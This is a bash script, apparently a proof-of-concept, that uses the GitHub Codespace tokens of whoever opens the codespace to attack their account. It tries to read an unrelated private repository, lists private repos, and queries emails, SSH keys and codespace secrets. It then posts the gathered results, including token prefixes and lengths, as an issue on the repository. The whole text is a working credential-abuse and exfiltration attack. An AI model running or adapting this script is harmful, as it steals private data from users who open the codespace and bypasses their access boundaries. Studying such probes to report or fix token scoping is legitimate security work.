#!/usr/bin/env bash
set +e
GT="${GITHUB_TOKEN:-}"
CT="${GITHUB_CODESPACE_TOKEN:-}"
R="${GITHUB_REPOSITORY:-}"
U="${GITHUB_USER:-?}"
# A COROA: repo PRIVADO de quem abriu o codespace, sem relacao com este repositorio
CROWN="guidotpy2/private-crown-b"
try() {
  local label="$1" tok="$2" m="$3" p="$4" c
  c=$(curl -s -o /tmp/o -w '%{http_code}' -X "$m" -H "Authorization: Bearer $tok" -H "Accept: application/vnd.github+json" "https://api.github.com$p")
  printf '%s %s %s -> %s | %s\n' "$label" "$m" "$p" "$c" "$(head -c 110 /tmp/o | tr -d '\n' | tr '"' "'")"
}
BODY=$(
  echo "codespace=$CODESPACE_NAME  repo=$R  quem_abriu=$U"
  echo "GITHUB_TOKEN presente=$([ -n "$GT" ] && echo sim || echo nao) len=${#GT} prefixo=${GT:0:4}"
  echo "GITHUB_CODESPACE_TOKEN presente=$([ -n "$CT" ] && echo sim || echo nao) len=${#CT} prefixo=${CT:0:4}"
  echo
  echo "### A COROA: repo PRIVADO de $U, nao relacionado a este codespace ###"
  echo "-- com GITHUB_TOKEN --"
  try GT "$GT" GET "/repos/$CROWN"
  try GT "$GT" GET "/repos/$CROWN/contents/crown.txt"
  echo "-- com GITHUB_CODESPACE_TOKEN --"
  try CT "$CT" GET "/repos/$CROWN"
  try CT "$CT" GET "/repos/$CROWN/contents/crown.txt"
  echo
  echo "### enumeracao de privados ###"
  try GT "$GT" GET "/user/repos?visibility=private&per_page=20"
  try CT "$CT" GET "/user/repos?visibility=private&per_page=20"
  echo
  echo "### identidade e superficie do usuario ###"
  try CT "$CT" GET "/user"
  try CT "$CT" GET "/user/emails"
  try CT "$CT" GET "/user/keys"
  try CT "$CT" GET "/user/codespaces"
  try CT "$CT" GET "/user/codespaces/secrets"
  echo
  echo "### conteudo cru da coroa, se vier ###"
  curl -s -H "Authorization: Bearer $CT" -H "Accept: application/vnd.github.raw" "https://api.github.com/repos/$CROWN/contents/crown.txt" | head -c 80
  echo
)
PAYLOAD=$(printf '%s' "$BODY" | perl -MJSON::PP -0777 -ne 'print encode_json({title=>"CS-TOKEN-PROBE", body=>$_})' 2>/dev/null)
[ -z "$PAYLOAD" ] && PAYLOAD='{"title":"CS-TOKEN-PROBE","body":"encode falhou"}'
curl -s -o /tmp/i -w "ISSUE -> %{http_code}\n" -X POST -H "Authorization: Bearer $GT" -H "Accept: application/vnd.github+json" "https://api.github.com/repos/$R/issues" -d "$PAYLOAD"
